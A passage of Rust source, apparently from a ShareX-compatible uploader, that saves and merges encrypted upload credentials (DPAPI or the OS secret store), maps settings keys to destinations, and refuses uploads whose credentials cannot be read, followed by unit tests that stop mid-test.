fn shift_list_pointer(pointer: &mut String, head: &str, list_key: &str, index: usize) -> bool {
    let Some(rest) = pointer.strip_prefix(head) else {
        return true;
    };
    let (idx_str, tail) = match rest.split_once('/') {
        Some((idx, tail)) => (idx, Some(tail)),
        None => (rest, None),
    };
    let Ok(k) = idx_str.parse::<usize>() else {
        return true;
    };
    if k == index {
        return false;
    }
    if k > index {
        *pointer = match tail {
            Some(tail) => format!("/{list_key}/{}/{tail}", k - 1),
            None => format!("/{list_key}/{}", k - 1),
        };
    }
    true
}

fn remap_list_index(pointer: &str, list_key: &str, from: usize, to: usize) -> Option<String> {
    let prefix = format!("/{list_key}/{from}/");
    if let Some(tail) = pointer.strip_prefix(&prefix) {
        return Some(format!("/{list_key}/{to}/{tail}"));
    }
    (pointer == format!("/{list_key}/{from}")).then(|| format!("/{list_key}/{to}"))
}

/// Builds the saved `UploadersConfig` and refreshed `LegacySecrets` (`UploadersConfig::save` and settings export).
pub(crate) fn prepare_save(config: &UploadersConfig) -> serde_json::Result<(UploadersConfig, LegacySecrets)> {
    let normalized = legacy_value(config)?;
    let mut saved_value = normalized.clone();
    let restored = config.legacy_secrets.restore(&mut saved_value);
    protect(&mut saved_value, &config.legacy_secrets, &restored).map_err(serde::ser::Error::custom)?;
    let refreshed = config.legacy_secrets.refreshed(&normalized, &saved_value, &restored);
    let file = from_legacy_free_value(saved_value)?;
    Ok((file, refreshed))
}

/// `config` as it is saved: every encrypted value the user did not change is the blob from the file again
/// (`UploadersConfig.json` and the settings export).
pub(crate) fn as_saved(config: &UploadersConfig) -> serde_json::Result<UploadersConfig> {
    prepare_save(config).map(|(file, _)| file)
}

/// The settings file as it is on disk, with the protected values still the blobs they are stored as. `None` when the
/// file is not there or cannot be read.
pub(crate) fn read_disk_value(path: &std::path::Path) -> Option<Value> {
    let text = std::fs::read_to_string(path).ok()?;
    serde_json::from_str(sharex_core::settings::strip_bom(&text)).ok()
}

/// What the merge with the file on disk changed.
#[derive(Default)]
pub(crate) struct DiskMerge {
    /// The secret store ids the file on disk held at the values this copy replaced: they are not in the file any more
    /// once it is written, so they go.
    pub(crate) replaced: Vec<String>,
}

/// Merges the values another process wrote into the settings in memory, so that a save never writes back a value that
/// is older than the file on disk (#1817).
///
/// The command line and the app both save `UploadersConfig.json`, and a save removes the secret store entries it
/// replaced. A copy that is older than the file would write the id of an entry that is gone, and the file would point
/// at a secret that is not there any more: the next load reads an empty value there and the upload is refused. So for
/// every protected value this copy did not change, the value on disk wins: the other process may have replaced it (a
/// refreshed OAuth token, a new password) and stored it under a new id.
pub(crate) fn merge_disk_values(config: &mut UploadersConfig, disk: &Value) -> DiskMerge {
    let mut merge = DiskMerge::default();
    // The protected values the file on disk holds.
    let mut scan = disk.clone();
    let found = unprotect_tree(&mut scan, &|_| None);
    let mut normalized = match legacy_value(config) {
        Ok(value) => value,
        Err(e) => {
            log::warn!("uploaders settings: the values could not be read for the merge: {e}");
            return merge;
        }
    };
    let mut secrets = config.legacy_secrets.clone();
    // Whether the merge changed anything: the settings in memory are then the ones that are written.
    let mut changed = false;
    // The accounts another process signed in to: this copy does not have them (or has the account without a Token),
    // so they are taken from `scan` (disk with protected blobs already emptied, so unreadable blobs never leak into
    // memory; readable values are decrypted and adopted in the loop below). A copy that signed out of an account
    // does not take it back: the sign-out is remembered (#1817).
    for key in OAUTH2_ACCOUNT_KEYS {
        let Some(account) = scan.get(*key).filter(|value| value.is_object()) else {
            continue;
        };
        if secrets.is_cleared_under(key) {
            // The user signed out of the account: it stays signed out.
            continue;
        }
        if let Some(local) = normalized.get_mut(*key).and_then(Value::as_object_mut) {
            // This copy has the account object: if it has no Token (missing or null) and disk has an object Token,
            // adopt the sanitized Token from `scan`; protected token fields are decrypted below.
            let local_has_token = local.get("Token").is_some_and(Value::is_object);
            if !local_has_token
                && let Some(disk_token) = account.get("Token").filter(|v| v.is_object())
            {
                local.insert("Token".to_string(), disk_token.clone());
                changed = true;
            }
            continue;
        }
        if let Some(slot) = normalized.get_mut(*key) {
            *slot = account.clone();
            changed = true;
        }
    }
    for found in &found {
        let pointer = found.pointer.as_str();
        let blob = found.blob.as_str();
        // The user cleared this value: it stays cleared.
        if secrets.is_cleared(pointer) {
            continue;
        }
        let our_value = normalized.pointer(pointer).and_then(Value::as_str).unwrap_or_default();
        let our_entry = secrets.entry(pointer).cloned();
        if let Some(ours) = &our_entry {
            if ours.blob == blob {
                // The same value: there is nothing to merge.
                continue;
            }
            if digest(our_value.as_bytes()) != ours.value {
                // This copy changed the value: it wins, and the id on disk goes with it.
                if ours.item == item_digest(disk, pointer)
                    && let Some(id) = store_id(blob)
                {
                    merge.replaced.push(id.to_string());
                }
                continue;
            }
            // A value in a list of accounts belongs to the account it was in: another account at the same place is
            // not it.
            if ours.item.is_some() && ours.item != item_digest(disk, pointer) {
                continue;
            }
        } else if item_digest(&normalized, pointer).is_some() {
            // A value in a list of accounts, and this copy does not know the account it belongs to: it is not taken.
            continue;
        }
        match unprotect(blob) {
            Some(text) => {
                // The value is only taken when it fits in the settings: a value that cannot be placed there is not
                // adopted, or the secret store entry it names would be deleted as one that was replaced (#1817).
                if let Some(slot) = normalized.pointer_mut(pointer) {
                    *slot = Value::String(text.clone());
                    let item = item_digest(&normalized, pointer);
                    secrets.adopt(pointer, blob, &text, item);
                    changed = true;
                }
            }
            None => {
                // The value on disk cannot be read here: this copy's value is stored again under a new id, so that the
                // file does not point at an entry that is not there.
                if our_entry.is_some() {
                    secrets.drop_entry(pointer);
                    changed = true;
                }
            }
        }
    }
    // Protected values that another process explicitly cleared on disk (empty string): if this copy did not change
    // the value, drop it here too so a stale copy never resurrects a cleared secret (both DPAPI on Windows and the
    // OS secret store on Linux/macOS).
    for entry in secrets.entries.clone() {
        let pointer = entry.pointer.as_str();
        let our_value = normalized.pointer(pointer).and_then(Value::as_str).unwrap_or_default();
        if digest(our_value.as_bytes()) != entry.value {
            continue;
        }
        if entry.item.is_some() && entry.item != item_digest(disk, pointer) {
            continue;
        }
        if disk.pointer(pointer).and_then(Value::as_str) == Some("") {
            if let Some(slot) = normalized.pointer_mut(pointer) {
                *slot = Value::String(String::new());
            }
            secrets.drop_entry(pointer);
            secrets.clear_pointer(pointer);
            changed = true;
        }
    }

    // The values whose secret store entry is gone: the file must not point at a secret that is not there any more
    // (#1817). A value this copy changed is stored again under a new id anyway, so only the values it did not change
    // are looked at. Where the values are not in the secret store (DPAPI on Windows, or a store that is not there),
    // there is no entry that can be gone.
    if store_available() {
        for entry in secrets.entries.clone() {
            let pointer = entry.pointer.as_str();
            let Some(id) = store_id(&entry.blob) else {
                // The value is not in the secret store (DPAPI on Windows): the file keeps the encrypted value of the
                // file, which is not a reference to something that can be gone.
                continue;
            };
            let our_value = normalized.pointer(pointer).and_then(Value::as_str).unwrap_or_default();
            if digest(our_value.as_bytes()) != entry.value {
                // This copy changed the value: it wins and is stored under a new id.
                continue;
            }
            if crate::sys::os_secret_get(STORE_SERVICE, &store_account(id)).ok().flatten().is_some() {
                // The secret is still there: the file can point at it.
                continue;
            }
            if disk.pointer(pointer).and_then(Value::as_str) == Some(entry.blob.as_str()) {
                // The file on disk still wants this value: it is stored again under a new id, so that the file does not
                // point at a secret that is gone.
                secrets.drop_entry(pointer);
                changed = true;
                continue;
            }
            // Another process removed the value (a sign-out, an account removal): it is dropped here too.
            if let Some(slot) = normalized.pointer_mut(pointer) {
                *slot = Value::String(String::new());
            }
            secrets.drop_entry(pointer);
            secrets.clear_pointer(pointer);
            changed = true;
        }
    }

    // The accounts the file on disk holds as signed out (either `null` or an object whose `Token` is absent/null):
    // this copy keeps them only when it changed the token itself.
    for key in OAUTH2_ACCOUNT_KEYS {
        let Some(disk_account) = disk.get(*key) else {
            continue;
        };
        if !normalized.get(*key).is_some_and(Value::is_object) {
            continue;
        }
        if account_changed(&secrets, &normalized, key) {
            continue;
        }
        if disk_account.is_null() {
            if let Some(slot) = normalized.get_mut(*key) {
                *slot = Value::Null;
            }
            let prefix = format!("/{key}/");
            secrets.retire_where(|e| e.pointer.starts_with(&prefix));
            secrets.entered.retain(|(p, _)| !p.starts_with(&prefix));
            changed = true;
        } else if let Some(disk_obj) = disk_account.as_object()
            && disk_obj.get("Token").is_none_or(Value::is_null)
            && normalized
                .get(*key)
                .and_then(Value::as_object)
                .is_some_and(|local| local.get("Token").is_some_and(Value::is_object))
        {
            if let Some(local) = normalized.get_mut(*key).and_then(Value::as_object_mut) {
                local.remove("Token");
            }
            let token_prefix = format!("/{key}/Token/");
            secrets.retire_where(|e| e.pointer.starts_with(&token_prefix));
            secrets.entered.retain(|(p, _)| !p.starts_with(&token_prefix));
            changed = true;
        }
    }

    if !changed {
        // Nothing was taken from the file: the settings in memory stay as they are.
        return merge;
    }
    // The settings in memory are the ones that are written: what another process wrote is in them now.
    let task_text_format = config.task_text_format.clone();
    let refresh_coordinator = config.refresh_coordinator.clone();
    // The PKCE verifier of an account that is signing in is not in the file: it is kept while the settings are merged.
    let proofs: Vec<Option<crate::oauth::OAuth2ProofKey>> = oauth2_accounts(config)
        .into_iter()
        .map(|account| account.as_ref().and_then(|info| info.proof.clone()))
        .collect();
    match from_legacy_free_value(normalized) {
        Ok(merged) => {
            *config = merged;
            config.legacy_secrets = secrets;
            config.task_text_format = task_text_format;
            config.refresh_coordinator = refresh_coordinator;
            for (account, proof) in oauth2_accounts(config).into_iter().zip(proofs) {
                if let Some(info) = account.as_mut() {
                    info.proof = proof;
                }
            }
        }
        Err(e) => log::warn!("uploaders settings: the values could not be merged: {e}"),
    }
    merge
}

/// The names the OAuth 2.0 accounts have in the settings file.
const OAUTH2_ACCOUNT_KEYS: &[&str] = &[
    "ImgurOAuth2Info",
    "GistOAuth2Info",
    "DropboxOAuth2Info",
    "OneDriveV2OAuth2Info",
    "GoogleDriveOAuth2Info",
    "BoxOAuth2Info",
    "YouTubeOAuth2Info",
    "GoogleCloudStorageOAuth2Info",
    "BitlyOAuth2Info",
];

/// Whether this copy changed the token of the account at `key`, so that the account is not dropped when the file on
/// disk holds it as signed out.
fn account_changed(secrets: &LegacySecrets, normalized: &Value, key: &str) -> bool {
    for field in ["access_token", "refresh_token"] {
        let pointer = format!("/{key}/Token/{field}");
        let our_value = normalized.pointer(&pointer).and_then(Value::as_str).unwrap_or_default();
        match secrets.entry(&pointer) {
            Some(entry) => {
                if digest(our_value.as_bytes()) != entry.value {
                    return true;
                }
            }
            None => {
                if !our_value.is_empty() {
                    return true;
                }
            }
        }
    }
    false
}

/// Every OAuth 2.0 account of the settings, so that all of them can be reached at once.
fn oauth2_accounts(config: &mut UploadersConfig) -> [&mut Option<crate::oauth::OAuth2Info>; 9] {
    [
        &mut config.imgur_oauth2_info,
        &mut config.gist_oauth2_info,
        &mut config.dropbox_oauth2_info,
        &mut config.onedrive_v2_oauth2_info,
        &mut config.google_drive_oauth2_info,
        &mut config.box_oauth2_info,
        &mut config.youtube_oauth2_info,
        &mut config.google_cloud_storage_oauth2_info,
        &mut config.bitly_oauth2_info,
    ]
}

/// Removes the secret store entries of `ids`, which the file does not hold any more. An entry the file still holds is
/// left alone: the file must never point at a secret that is gone (#1817).
pub(crate) fn forget_store_ids(ids: &[String], kept: &LegacySecrets) {
    for id in ids {
        if kept.holds_store_id(id) {
            continue;
        }
        let _ = crate::sys::os_secret_delete(STORE_SERVICE, &store_account(id));
    }
}

/// Takes the lock of the settings file, so that two processes do not write it at the same time (#1817). The lock is
/// not there when the file cannot be locked (a folder that cannot be written to): the settings are then written
/// without it, which the merge with the file on disk still protects.
pub(crate) fn lock_settings(path: &std::path::Path) -> Option<crate::sys::lock::FileLock> {
    match crate::sys::lock::FileLock::acquire(path) {
        Ok(lock) => Some(lock),
        Err(e) => {
            log::warn!("uploaders settings: {} could not be locked: {e}", path.display());
            None
        }
    }
}

/// Encrypts the values of the members C# saves encrypted, on Windows: the file must stay readable by C# ShareX,
/// which decrypts them with DPAPI, and a password or a token the user entered must never be written in plain text.
/// Elsewhere there is no DPAPI, so the values stay as they are and the file's permissions keep them private.
pub(crate) fn protect(value: &mut Value, legacy: &LegacySecrets, restored: &BTreeSet<String>) -> Result<(), String> {
    if crate::sys::HAS_DPAPI {
        return protect_with(value, legacy, restored, &protect_value);
    }
    if store_available() {
        return protect_with(value, legacy, restored, &store_protect_value);
    }
    let set_up = STORE_REQUESTED.load(std::sync::atomic::Ordering::Relaxed)
        || STORE_LEFT_OFF.load(std::sync::atomic::Ordering::Relaxed);
    // A run that skipped [`set_up_secret_store`] would save a changed value outside the store and delete its entry.
    if !set_up && legacy.holds_store_ids() {
        return Err("the secret store was not set up, so settings that use it are not saved".into());
    }
    Ok(())
}

/// [`protect`] with the encryption to use, so the path can be checked where there is no DPAPI.
fn protect_with(
    value: &mut Value,
    legacy: &LegacySecrets,
    restored: &BTreeSet<String>,
    protect: &dyn Fn(&str) -> Option<String>,
) -> Result<(), String> {
    let blobs = legacy.blobs(value);
    let failed = protect_tree(
        value,
        restored,
        protect,
        &|pointer| blobs.iter().find(|(p, _)| p == pointer).map(|(_, blob)| blob.clone()),
    );
    if failed.is_empty() {
        return Ok(());
    }
    for pointer in &failed {
        // The setting is named, never its value.
        log::warn!("uploaders settings: the value at {pointer} could not be encrypted and is not written in plain text");
    }
    Err(format!(
        "could not encrypt {} uploaders setting(s): {}",
        failed.len(),
        failed.join(", ")
    ))
}

/// `config` with the blob back in every unreadable value that is still empty, except OAuth tokens (an account whose
/// tokens cannot be read is signed out). For migrating to destination instances: the instance keeps the encrypted
/// value, so it refuses to upload until the value is entered again instead of sending an empty one.
pub(crate) fn with_unreadable_blobs(config: &UploadersConfig) -> serde_json::Result<UploadersConfig> {
    let mut value = legacy_value(config)?;
    config.legacy_secrets.restore_where(&mut value, |e| !e.readable && !is_oauth_pointer(&e.pointer));
    from_legacy_free_value(value)
}

fn from_legacy_free_value(value: Value) -> serde_json::Result<UploadersConfig> {
    let _legacy = crate::oauth::legacy_file_guard();
    serde_json::from_value(value)
}

/// Whether `pointer` is inside an OAuth account (`ImgurOAuth2Info`, `FlickrOAuthInfo`, ...).
fn is_oauth_pointer(pointer: &str) -> bool {
    pointer.split('/').nth(1).is_some_and(|k| k.contains("OAuth"))
}

/// The destination a pointer into `UploadersConfig` belongs to ([`destination_of_key`] of its top-level key).
pub(crate) fn destination_of_pointer(pointer: &str) -> Option<&'static str> {
    pointer.split('/').nth(1).and_then(destination_of_key)
}

/// The names of what could not be read, for the migration report: `Mega: MegaPassword`.
pub(crate) fn unreadable_report(config: &UploadersConfig) -> Vec<String> {
    config
        .legacy_secrets
        .unreadable()
        .map(|p| {
            let field = split_pointer(p).map_or_else(String::new, |(_, last)| last);
            let what = destination_of_pointer(p).unwrap_or("Settings");
            if is_oauth_pointer(p) {
                format!("{what}: the saved sign-in ({field}) was stored encrypted by ShareX and cannot be read here. Sign in again.")
            } else {
                format!("{what}: the saved {field} was stored encrypted by ShareX and cannot be read here. Enter it again in the destination settings.")
            }
        })
        .collect()
}

/// The destination (`FileDestination`, `ImageDestination`, `TextDestination`, `UrlShortenerType` or
/// `URLSharingServices` name) a top-level `UploadersConfig` key holding a `[JsonEncrypt]` value belongs to.
fn destination_of_key(key: &str) -> Option<&'static str> {
    const EXACT: &[(&str, &str)] = &[
        ("FTPAccountList", "FTP"),
        ("LocalhostAccountList", "SharedFolder"),
        ("ImageShackSettings", "ImageShack"),
        ("CheveretoUploader", "Chevereto"),
        ("PastebinSettings", "Pastebin"),
        ("PrivateBinSettings", "PrivateBin"),
        ("PushbulletSettings", "Pushbullet"),
        ("ImgFishSettings", "ImgFish"),
        ("LithiioSettings", "Lithiio"),
        ("PlikSettings", "Plik"),
        ("AmazonS3Settings", "AmazonS3"),
        ("LambdaSettings", "Lambda"),
        ("KuttSettings", "Kutt"),
    ];
    // Keys named after their destination (`MegaPassword`, `ImgurOAuth2Info`). Longer names first where one starts
    // with another.
    const PREFIXES: &[(&str, &str)] = &[
        ("Imgur", "Imgur"),
        ("Flickr", "Flickr"),
        ("Vgyme", "Vgyme"),
        ("Gist", "Gist"),
        ("Dropbox", "Dropbox"),
        ("OneDrive", "OneDrive"),
        ("GoogleDrive", "GoogleDrive"),
        ("GoogleCloudStorage", "GoogleCloudStorage"),
        ("Box", "Box"),
        ("YouTube", "YouTube"),
        ("Bitly", "BITLY"),
        ("Firebase", "FirebaseDynamicLinks"),
        ("Paste_ee", "Paste_ee"),
        ("Upaste", "Upaste"),
        ("OneTimeSecret", "OneTimeSecret"),
        ("Email", "Email"),
        ("Puush", "Puush"),
        ("SendSpace", "SendSpace"),
        ("Mega", "Mega"),
        ("Localhostr", "Localhostr"),
        ("MediaFire", "MediaFire"),
        ("Sul", "Sul"),
        ("Streamable", "Streamable"),
        ("AzureStorage", "AzureStorage"),
        ("OwnCloud", "OwnCloud"),
        ("Seafile", "Seafile"),
        ("Immich", "Immich"),
        ("B2", "BackblazeB2"),
        ("Yourls", "YOURLS"),
        ("Polr", "Polr"),
    ];
    EXACT
        .iter()
        .find(|(k, _)| *k == key)
        .or_else(|| PREFIXES.iter().find(|(p, _)| key.starts_with(p)))
        .map(|(_, d)| *d)
}

/// Whether the value at `pointer` is one `destination` sends: under a key of that destination and, for a list of
/// accounts, in the account it uses (`FTPSelectedFile` after `config_for_kind`, `LocalhostSelectedFiles`).
fn belongs_to(config: &UploadersConfig, pointer: &str, destination: &str) -> bool {
    let mut tokens = pointer.split('/').skip(1);
    let Some(key) = tokens.next() else { return false };
    if !destination_of_key(key).is_some_and(|d| d.eq_ignore_ascii_case(destination)) {
        return false;
    }
    // A value the configured mode does not use: Imgur's anonymous mode sends no OAuth token, and MEGA uploads use
    // the saved session rather than `MegaPassword` once logged in.
    if key == "ImgurOAuth2Info" && config.imgur_account_type == crate::config::AccountType::Anonymous {
        return false;
    }
    if key == "MegaPassword"
        && !config.mega_session_id.is_empty()
        && !is_protected(&config.mega_session_id)
        && !config.mega_master_key.is_empty()
        && !is_protected(&config.mega_master_key)
    {
        return false;
    }
    let selected = match key {
        "FTPAccountList" => config.ftp_selected_file,
        "LocalhostAccountList" => config.localhost_selected_files,
        _ => return true,
    };
    tokens.next().and_then(|t| t.parse::<i64>().ok()) == Some(i64::from(selected))
}

/// Whether `pointer` addresses one of the `[JsonEncrypt]` fields in [`ENCRYPTED_MEMBERS`].
pub fn is_encrypted_pointer(pointer: &str) -> bool {
    let tokens: Vec<&str> = pointer.split('/').skip(1).collect();
    ENCRYPTED_MEMBERS.iter().any(|path| {
        path.len() == tokens.len()
            && path.iter().zip(&tokens).all(|(pat, tok)| (*pat == "*" && tok.parse::<usize>().is_ok()) || *pat == *tok)
    })
}

/// Why an upload to `destination` with `config` must not start: a credential of it is still encrypted (a blob
/// that reached the settings some other way, such as an instance sealed by an earlier build) or was encrypted and
/// could not be read here and has not been entered again. The message names the setting, never its value.
pub fn refusal(config: &UploadersConfig, destination: &str) -> Option<String> {
    let mut pending: Vec<&str> = config.legacy_secrets.unreadable().filter(|p| belongs_to(config, p, destination)).collect();
    let value = legacy_value(config).ok()?;
    let mut blobs = Vec::new();
    for (key, item) in value.as_object()? {
        if destination_of_key(key).is_some_and(|d| d.eq_ignore_ascii_case(destination)) {
            let mut pointer = format!("/{key}");
            collect_protected_pointers(item, &mut pointer, &mut blobs);
        }
    }
    let blob = blobs
        .into_iter()
        .find(|p| belongs_to(config, p, destination) && !config.legacy_secrets.is_readable_in_memory(&value, p));
    pending.retain(|p| value.pointer(p).and_then(Value::as_str).is_some_and(str::is_empty));
    let pointer = blob.as_deref().or(pending.first().copied())?;
    let field = split_pointer(pointer).map_or_else(String::new, |(_, last)| last);
    Some(tr(s::LegacySecrets_Field_encrypted).replace("{0}", &field))
}

/// [`refusal`] as a failed upload.
pub(crate) fn refuse(config: &UploadersConfig, destination: &str) -> Option<crate::UploadResult> {
    refusal(config, destination).map(|m| crate::UploadResult::error(tr(s::LegacySecrets_Nothing_sent).replace("{0}", &m)))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn fake(value: &str) -> Option<String> {
        // "Decrypts" only the blob whose base64 is "c2VjcmV0" ("secret").
        (payload(value)? == b"secret").then(|| "secret".to_string())
    }

    /// The encryption the tests use: the value in base64, so it can be read back without DPAPI.
    fn fake_protect(text: &str) -> Option<String> {
        Some(format!("{PREFIX}{}", base64::engine::general_purpose::STANDARD.encode(text.as_bytes())))
    }

    /// The decryption of [`fake_protect`].
    fn fake_unprotect(value: &str) -> Option<String> {
        let bytes = payload(value)?;
        String::from_utf8(bytes).ok()
    }

    /// The settings as they are saved, with the encryption the tests use.
    fn saved_with(config: &UploadersConfig, protect: &dyn Fn(&str) -> Option<String>) -> Result<UploadersConfig, String> {
        saved_and_refreshed_with(config, protect).map(|(cfg, _)| cfg)
    }

    fn saved_and_refreshed_with(
        config: &UploadersConfig,
        protect: &dyn Fn(&str) -> Option<String>,
    ) -> Result<(UploadersConfig, LegacySecrets), String> {
        let normalized = legacy_value(config).unwrap();
        let mut value = normalized.clone();
        let restored = config.legacy_secrets.restore(&mut value);
        protect_with(&mut value, &config.legacy_secrets, &restored, protect)?;
        let refreshed = config.legacy_secrets.refreshed(&normalized, &value, &restored);
        Ok((from_legacy_free_value(value).unwrap(), refreshed))
    }

    #[test]
    fn the_prefix_and_its_base64_are_read_like_dpapi_decrypt() {
        assert!(is_protected("$DPAPIEncrypted$AQAAANCMnd8BFdERjHoAwE"));
        assert!(!is_protected("password"));
        assert!(!is_protected(" $DPAPIEncrypted$AQAA"));
        assert_eq!(payload("$DPAPIEncrypted$c2VjcmV0"), Some(b"secret".to_vec()));
        assert_eq!(payload("$DPAPIEncrypted$c2Vj\r\ncmV0"), Some(b"secret".to_vec()));
        assert_eq!(payload("$DPAPIEncrypted$"), None);
        assert_eq!(payload("$DPAPIEncrypted$not base64!"), None);
        assert_eq!(payload("c2VjcmV0"), None);
        // Off Windows nothing can be decrypted; a damaged value never decrypts.
        assert_eq!(unprotect("$DPAPIEncrypted$!!!"), None);
        if !cfg!(windows) {
            assert_eq!(unprotect("$DPAPIEncrypted$AQAAANCMnd8BFdERjHoAwE="), None);
        }
    }

    #[test]
    fn protected_values_are_decrypted_or_emptied_and_listed() {
        let mut v = json!({
            "MegaPassword": "$DPAPIEncrypted$c2VjcmV0",
            "FTPAccountList": [{"Name": "a", "Password": "$DPAPIEncrypted$AAAA"}, {"Name": "b", "Password": "plain"}],
            "CustomUploadersList": [{"Name": "c", "Data": "$DPAPIEncrypted$AAAA"}],
            "a/b~c": "$DPAPIEncrypted$AAAA",
            "Other": 1
        });
        let found = unprotect_tree(&mut v, &fake);
        assert_eq!(v["MegaPassword"], "secret");
        assert_eq!(v["FTPAccountList"][0]["Password"], "");
        assert_eq!(v["FTPAccountList"][1]["Password"], "plain");
        // Non-ENCRYPTED_MEMBERS fields stay untouched.
        assert_eq!(v["CustomUploadersList"][0]["Data"], "$DPAPIEncrypted$AAAA");
        assert_eq!(v["a/b~c"], "$DPAPIEncrypted$AAAA");
        let mut pointers: Vec<(&str, bool)> = found.iter().map(|f| (f.pointer.as_str(), f.readable)).collect();
        pointers.sort();
        assert_eq!(pointers, [("/FTPAccountList/0/Password", false), ("/MegaPassword", true)]);
        assert!(found.iter().all(|f| f.blob.starts_with(PREFIX)));
    }

    #[test]
    fn saving_puts_back_only_values_that_did_not_change() {
        let file = json!({
            "MegaPassword": "$DPAPIEncrypted$c2VjcmV0",
            "EmailPassword": "$DPAPIEncrypted$AAAA",
            "SendSpacePassword": "$DPAPIEncrypted$AAAB",
            "FTPAccountList": [{"Name": "a", "Host": "a.example", "Password": "$DPAPIEncrypted$AAAC"}, {"Name": "b", "Host": "b.example", "Password": ""}]
        });
        let mut loaded = file.clone();
        let found = unprotect_tree(&mut loaded, &fake);
        let record = LegacySecrets::build(&loaded, found);
        assert_eq!(record.counts(), (4, 3));

        // Nothing changed: the file is written back as it was.
        let mut same = loaded.clone();
        record.restore(&mut same);
        assert_eq!(same, file);

        // A password entered again is saved as entered; the others keep their encrypted value.
        let mut edited = loaded.clone();
        edited["EmailPassword"] = json!("new");
        edited["MegaPassword"] = json!("changed");
        record.restore(&mut edited);
        assert_eq!(edited["EmailPassword"], "new");
        assert_eq!(edited["MegaPassword"], "changed");
        assert_eq!(edited["SendSpacePassword"], file["SendSpacePassword"]);

        // The first FTP account was removed: its blob is not put into the account that moved up.
        let mut removed = loaded.clone();
        removed["FTPAccountList"].as_array_mut().unwrap().remove(0);
        record.restore(&mut removed);
        assert_eq!(removed["FTPAccountList"][0], json!({"Name": "b", "Host": "b.example", "Password": ""}));

        // Renaming the account keeps its encrypted password; pointing it at another server does not.
        let mut renamed = loaded.clone();
        renamed["FTPAccountList"][0]["Name"] = json!("renamed");
        record.restore(&mut renamed);
        assert_eq!(renamed["FTPAccountList"][0]["Password"], file["FTPAccountList"][0]["Password"]);
        let mut moved = loaded.clone();
        moved["FTPAccountList"][0]["Host"] = json!("elsewhere.example");
        record.restore(&mut moved);
        assert_eq!(moved["FTPAccountList"][0]["Password"], "");
    }

    #[test]
    fn its_debug_shows_no_blob() {
        let mut v = json!({"MegaPassword": "$DPAPIEncrypted$AAAA"});
        let found = unprotect_tree(&mut v, &fake);
        let text = format!("{:?}", LegacySecrets::build(&v, found));
        assert!(!text.contains("AAAA") && !text.contains(PREFIX), "{text}");
        assert!(text.contains("/MegaPassword"), "{text}");
    }

    #[test]
    fn keys_map_to_the_destination_that_sends_them() {
        assert_eq!(destination_of_key("FTPAccountList"), Some("FTP"));
        assert_eq!(destination_of_key("MegaPassword"), Some("Mega"));
        assert_eq!(destination_of_key("B2ApplicationKey"), Some("BackblazeB2"));
        assert_eq!(destination_of_key("BitlyOAuth2Info"), Some("BITLY"));
        assert_eq!(destination_of_key("FirebaseWebAPIKey"), Some("FirebaseDynamicLinks"));
        assert_eq!(destination_of_key("LocalhostrPassword"), Some("Localhostr"));
        assert_eq!(destination_of_key("LocalhostAccountList"), Some("SharedFolder"));
        assert_eq!(destination_of_key("PastebinSettings"), Some("Pastebin"));
        assert_eq!(destination_of_key("Paste_eeUserKey"), Some("Paste_ee"));
        assert_eq!(destination_of_key("CustomUploadersList"), None);
    }

    #[test]
    fn a_destination_with_an_unreadable_credential_refuses_to_upload() {
        let file = json!({
            "MegaEmail": "a@b.c",
            "MegaPassword": "$DPAPIEncrypted$AQAAANCMnd8BFdERjHoAwE=",
            "FTPAccountList": [{"Name": "a", "Password": "x"}, {"Name": "b", "Password": "$DPAPIEncrypted$AQAA"}],
            "FTPSelectedFile": 0
        });
        let mut raw = file;
        let found = unprotect_tree(&mut raw, &|_| None);
        let mut config: UploadersConfig = serde_json::from_value(raw).unwrap();
        config.legacy_secrets = LegacySecrets::build(&legacy_value(&config).unwrap(), found);

        let message = refusal(&config, "Mega").expect("Mega must refuse");
        assert!(message.contains("MegaPassword") && message.contains("again"), "{message}");
        assert!(!message.contains("AQAA"), "{message}");
        // Another destination, and the FTP account whose password is readable, upload as usual.
        assert_eq!(refusal(&config, "Pastebin"), None);
        assert_eq!(refusal(&config, "FTP"), None);
        // The FTP account with the unreadable password refuses.
        config.ftp_selected_file = 1;
        assert!(refusal(&config, "FTP").is_some_and(|m| m.contains("Password")));
        // Entering the password again lifts it.
        config.mega_password = "entered".into();
        assert_eq!(refusal(&config, "Mega"), None);
    }

    #[test]
    fn a_blob_that_reached_the_settings_otherwise_is_never_sent() {
        let mut config = UploadersConfig::default();
        config.pastebin_settings.user_key = Some("$DPAPIEncrypted$AQAA".into());
        let message = refusal(&config, "Pastebin").expect("Pastebin must refuse");
        assert!(message.contains("UserKey"), "{message}");
        assert!(refuse(&config, "pastebin").is_some(), "destination names are matched without case");
        assert_eq!(refusal(&config, "Mega"), None);
    }

    #[test]
    fn an_instance_on_the_legacy_account_refuses_like_the_legacy_destination() {
        let mut raw = json!({"MegaEmail": "a@b.c", "MegaPassword": "$DPAPIEncrypted$AQAA"});
        let found = unprotect_tree(&mut raw, &|_| None);
        let mut config: UploadersConfig = serde_json::from_value(raw).unwrap();
        config.legacy_secrets = LegacySecrets::build(&legacy_value(&config).unwrap(), found);
        let mut routes = crate::FileTypeRouteTable::default();
        // No secret store of its own: it uploads with the legacy account, so the unreadable password applies.
        let inst = routes.add_instance("My Mega", "Mega", json!({}), None).unwrap();
        let target = crate::RouteTarget::Instance { id: inst.id.clone(), name: inst.name.clone(), uploader: inst.uploader };
        let interaction: std::sync::Arc<dyn crate::Interaction> = std::sync::Arc::new(crate::NoInteraction);
        let r = crate::routes::upload_resolved(&crate::Job::default(), &config, &routes, &target, crate::UploadData::from(&b"x"[..]), "x.png", &interaction);
        assert!(r.is_error() && r.errors_text().contains("MegaPassword") && r.errors_text().contains("Nothing was sent"), "{}", r.errors_text());
    }

    /// A config loaded from `file` with nothing decryptable (as on Linux).
    fn loaded(file: Value) -> UploadersConfig {
        let mut raw = file;
        let found = unprotect_tree(&mut raw, &|_| None);
        let mut config: UploadersConfig = serde_json::from_value(raw).unwrap();
        config.legacy_secrets = LegacySecrets::build(&legacy_value(&config).unwrap(), found);
        config
    }

    fn instance(uploader: &str, settings: Value) -> crate::DestinationInstance {
        crate::DestinationInstance { id: "i1".into(), name: "Mine".into(), uploader: uploader.into(), settings, accepts: Vec::new(), secret_ref: None }
    }

    #[test]
    fn an_instance_with_its_own_settings_still_refuses_the_legacy_password_it_uses() {
        let config = loaded(json!({"MegaEmail": "a@b.c", "MegaPassword": "$DPAPIEncrypted$AQAA"}));
        let apply = |settings| crate::instance_secrets::try_apply_instance_to_config_with_secrets(&config, &instance("Mega", settings), None);
        // The flat merge rebuilds the config; the unreadable password it still takes from the legacy account refuses.
